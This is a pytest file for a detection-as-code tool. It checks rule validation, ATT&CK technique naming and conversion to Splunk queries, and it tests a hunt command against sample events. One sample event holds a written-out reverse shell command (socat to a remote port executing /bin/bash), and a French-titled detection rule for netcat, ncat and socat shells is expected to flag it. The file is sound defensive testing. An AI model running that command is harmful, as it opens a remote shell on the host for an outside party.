import json

from dac.cli import main


def test_validate_passes() -> None:
    assert main(["validate"]) == 0


def test_test_command_passes() -> None:
    assert main(["test"]) == 0


def test_coverage_is_up_to_date() -> None:
    assert main(["coverage", "--check"]) == 0


def test_every_technique_has_a_name() -> None:
    from dac.attack import TECHNIQUES
    from dac.cases import rule_files
    from dac.cli import _techniques
    from dac.engine import load_collection

    used = {t for r in load_collection(rule_files()).rules for t in _techniques(r)}
    assert used <= set(TECHNIQUES), used - set(TECHNIQUES)


def test_convert_writes_queries(tmp_path) -> None:
    assert main(["convert", "-t", "splunk", "-o", str(tmp_path)]) == 0
    files = list((tmp_path / "splunk").glob("*.spl"))
    assert len(files) >= 15
    brute = (tmp_path / "splunk" / "sshd_lnx_bruteforce_correlation.spl").read_text()
    assert "event_count >= 5" in brute


def test_hunt_finds_attack_in_sample(tmp_path, capsys) -> None:
    sample = tmp_path / "events.jsonl"
    events = [
        {"Image": "/usr/bin/socat", "CommandLine": "socat TCP:10.0.0.5:4444 EXEC:/bin/bash"},
        {"Image": "/usr/bin/ls", "CommandLine": "ls -la"},
    ]
    sample.write_text("\n".join(json.dumps(e) for e in events))
    assert main(["hunt", str(sample)]) == 0
    out = [json.loads(line) for line in capsys.readouterr().out.splitlines()]
    assert [a["rule"] for a in out] == ["Reverse shell lancé avec netcat, ncat ou socat"]
